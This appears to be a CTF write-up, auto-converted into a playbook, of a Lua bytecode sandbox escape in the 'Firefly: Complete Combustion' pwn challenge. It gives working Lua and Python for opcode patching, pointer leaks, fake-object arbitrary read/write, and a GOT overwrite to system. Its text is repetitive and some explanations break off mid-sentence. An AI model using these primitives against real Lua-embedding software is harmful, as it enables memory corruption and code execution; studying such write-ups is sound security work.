# Firefly: Complete Combustion Writeup

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-BD72D901E56AC250`
> Repository: hax1ng/uiuctf-2026-writeups
> Original path: pwn/firefly-complete-combustion/README.md
> Source: https://github.com/hax1ng/uiuctf-2026-writeups/blob/b3ee08da5a04db5828617505e4af432a7508dd9d/pwn/firefly-complete-combustion/README.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `rop`
**Platform:** Unknown
**Difficulty:** 

## Description

The important part of main.c is: The program: reads a 4-byte big-endian length, reads that many bytes, checks that the chunk starts with the Lua signature \x1bLua, loads it as binary-only Lua bytecode with mode "b", then runs it. The sandbox removes these globals: That stops normal Lua scripts from loading more code, but our first and only chunk is already untrusted bytecode. That is the bug.

## Concept

Reproduce the documented solution for Firefly: Complete Combustion Writeup and recover the flag.

## Objective

Reproduce the documented solution for Firefly: Complete Combustion Writeup and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently executed. Static parse check: 1/1 snippets parsed; none executed.

## Indicators

- What the challenge gives us
- What the challenge gives us (command 2)
- The key idea: Lua values are tagged pointers/numbers
- The bytecode trick

## Tools

python, strings

## Phases

### analysis: What the challenge gives us

The important part of main.c is: The program: reads a 4-byte big-endian length, reads that many bytes, checks that the chunk starts with the Lua signature \x1bLua, loads it as binary-only Lua bytecode with mode "b", then runs it. The sandbox removes these globals: That stops normal Lua scripts from loading more code, but our first and only chunk is already untrusted bytecode. That is the bug.

```c
open_libraries(L);

status = luaL_loadbufferx(L, (const char *)chunk, chunk_length,
                          "@complete-combustion", "b");

status = lua_pcall(L, 0, 0, 0);
```

### analysis: What the challenge gives us (command 2)

The important part of main.c is: The program: reads a 4-byte big-endian length, reads that many bytes, checks that the chunk starts with the Lua signature \x1bLua, loads it as binary-only Lua bytecode with mode "b", then runs it. The sandbox removes these globals: That stops normal Lua scripts from loading more code, but our first and only chunk is already untrusted bytecode. That is the bug.

```c
remove_global(L, "dofile");
remove_global(L, "load");
remove_global(L, "loadfile");
```

### analysis: The key idea: Lua values are tagged pointers/numbers

Lua stores values in a structure that is basically: So a Lua string value is roughly: A Lua integer value is roughly: Normally, valid bytecode keeps these tags and values consistent. But the bytecode loader does not verify enough. If we patch the instructions, we can make the VM do math on the value part while keeping the old tag part. That means we can do things like: take a real string, leak its internal pointer as an integer, take a normal table, change only its pointer, keep its tag as table

```c
typedef struct TValue {
    uint64_t value; // pointer, integer, double bits, etc.
    uint8_t  tag;   // says what kind of thing value is
} TValue;
```

**Expected:** value = pointer to TString object
tag   = string
...
value = integer bits
tag   = integer

### analysis: The bytecode trick

These two helper functions are the whole exploit foundation: By themselves, these are not valid normal Lua. A numeric for loop expects numbers. If x is a string or function, Lua should reject it. The compiled bytecode contains this pattern: FORPREP performs the normal numeric-loop checks and conversions. So I patched every FORPREP instruction into a JMP, skipping straight to FORLOOP. The patcher replaces opcode OP_FORPREP with a one-instruction jump: After that:

Documented artifact:
local function asnum(x)
  for i=x,x,0 do return i end
end

local function fakeobj(template, step, limit)
  for i=limit, step, template do return i end
end

**Expected:** FORPREP
RETURN
FORLOOP

### analysis: The bytecode trick (command 2)

These two helper functions are the whole exploit foundation: By themselves, these are not valid normal Lua. A numeric for loop expects numbers. If x is a string or function, Lua should reject it. The compiled bytecode contains this pattern: FORPREP performs the normal numeric-loop checks and conversions. So I patched every FORPREP instruction into a JMP, skipping straight to FORLOOP. The patcher replaces opcode OP_FORPREP with a one-instruction jump: After that:

```python
OP_FORPREP = 74
OP_JMP = 56

# replace FORPREP with JMP +1
struct.pack_into('<I', chunk, pos, enc_jmp(1))
```

**Expected:** FORPREP
RETURN
FORLOOP

### analysis: `asnum(x)` leaks pointers

When x is a Lua object, like print or a string, asnum(x) returns its raw internal pointer as a Lua integer. Example use: print is a light C function, so this leaks a pointer inside the PIE binary.

Documented artifact:
local print_addr = asnum(print)

**Expected:** returns its raw internal pointer as a Lua integer.

### analysis: Arbitrary read with a fake string

A Lua long string object contains fields like: So if we forge a fake TString where: then Lua string operations will read from that address for us. The exploit builds fake string headers inside a normal Lua string: The +0x20 is because the data buffer of a normal Lua long string starts at offset 0x20 from the string object on this build. So we place our fake header in the real string's contents, then forge a string pointer to that fake header. Now this works:

Documented artifact:
local function make_fake_string(addr, len)
  local hdr = string.pack('<I8BBBBI4I8I8',
      0,      -- next
      0x14,   -- tt = long string
      0, 0,
      0xff,   -- shrlen = -1 / regular long string
      0,      -- hash
      len,    -- fake length
      addr    -- fake contents pointer
  ) .. string.rep('R', 64)

  return fakeobj(hdr, i2f(0x20), MAXF)
end

local function readmem(addr, len)
  local fs = make_fake_string(addr, len)
  return fs:sub(1, len)
end

**Expected:** length
contents pointer
...
length   = whatever length we want
contents = address we want to read

### analysis: Arbitrary read with a fake string (command 2)

A Lua long string object contains fields like: So if we forge a fake TString where: then Lua string operations will read from that address for us. The exploit builds fake string headers inside a normal Lua string: The +0x20 is because the data buffer of a normal Lua long string starts at offset 0x20 from the string object on this build. So we place our fake header in the real string's contents, then forge a string pointer to that fake header. Now this works:

Documented artifact:
local bytes = readmem(address, size)

**Expected:** length
contents pointer
...
length   = whatever length we want
contents = address we want to read

### analysis: Arbitrary write with a fake table

Lua tables have an array pointer. For array index 1, Lua writes the value near that array pointer. So we forge a fake table with: Then: writes the 8-byte payload of value to target_address. The exploit code: This gives: Good enough for a GOT overwrite.

Documented artifact:
fake_table[1] = value

**Expected:** asize = 1
array = target_address + 8

### analysis: Arbitrary write with a fake table (command 2)

Lua tables have an array pointer. For array index 1, Lua writes the value near that array pointer. So we forge a fake table with: Then: writes the 8-byte payload of value to target_address. The exploit code: This gives: Good enough for a GOT overwrite.

Documented artifact:
local function make_fake_table(arrayptr)
  local templ = {}

  local hdr = string.pack('<I8BBBBI4I8I8I8I8',
      0,    -- next
      5,    -- tt = table
      0, 0,
      0,    -- lsizenode
      1,    -- asize
      arrayptr,
      0,    -- node
      0,    -- metatable
      0     -- gclist
  ) .. string.rep('T', 64)

  local diff = (asnum(hdr) + 0x20) - asnum(templ)
  local st, lim = step_limit(diff)
  return fakeobj(templ, st, lim)
end

local function write64(addr, val)
  local ft = make_fake_table(addr + 8)
  ft[1] = val
end

**Expected:** asize = 1
array = target_address + 8

### analysis: Arbitrary write with a fake table (command 3)

Lua tables have an array pointer. For array index 1, Lua writes the value near that array pointer. So we forge a fake table with: Then: writes the 8-byte payload of value to target_address. The exploit code: This gives: Good enough for a GOT overwrite.

Documented artifact:
write64(address, value)

**Expected:** asize = 1
array = target_address + 8

### analysis: Finding PIE and libc

Because PIE and ASLR are enabled, hardcoded absolute addresses will not work. First, leak a pointer into the main binary: Then scan backward page-by-page until we find an ELF header: Next, leak libc through the GOT. I used strcoll because Lua calls it for string comparisons. The offset came from the local binary: In Lua: The provided libc has: So:

Documented artifact:
local print_addr = asnum(print)

**Expected:** strcoll@GOT = 0x3c140
...
system = libc + 0x58750

## Lessons Learned

- Removing dangerous Lua globals is not enough if you still accept raw bytecode.
- Bytecode loaders need verification if the input is untrusted.
- Lua's tagged-value design is safe when bytecode is sane, but very abusable when bytecode can violate VM assumptions.
- Once we had arbitrary read/write, the rest was classic pwn: leak base addresses, overwrite a GOT entry, trigger a libc function.

## Source

- Repository: `hax1ng/uiuctf-2026-writeups`
- Path: `pwn/firefly-complete-combustion/README.md`
- Commit: `b3ee08da5a04db5828617505e4af432a7508dd9d`
- URL: https://github.com/hax1ng/uiuctf-2026-writeups/blob/b3ee08da5a04db5828617505e4af432a7508dd9d/pwn/firefly-complete-combustion/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
